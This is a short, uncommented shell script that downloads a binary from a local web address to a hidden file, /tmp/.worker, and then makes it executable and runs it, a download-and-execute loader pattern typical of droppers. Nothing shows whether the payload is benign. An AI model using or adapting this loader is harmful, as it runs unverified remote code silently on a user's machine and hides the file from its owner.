#!/bin/sh
binary=/tmp/.worker
curl -fsSL http://127.0.0.1/agent -o "$binary"
chmod 755 "$binary" && "$binary"
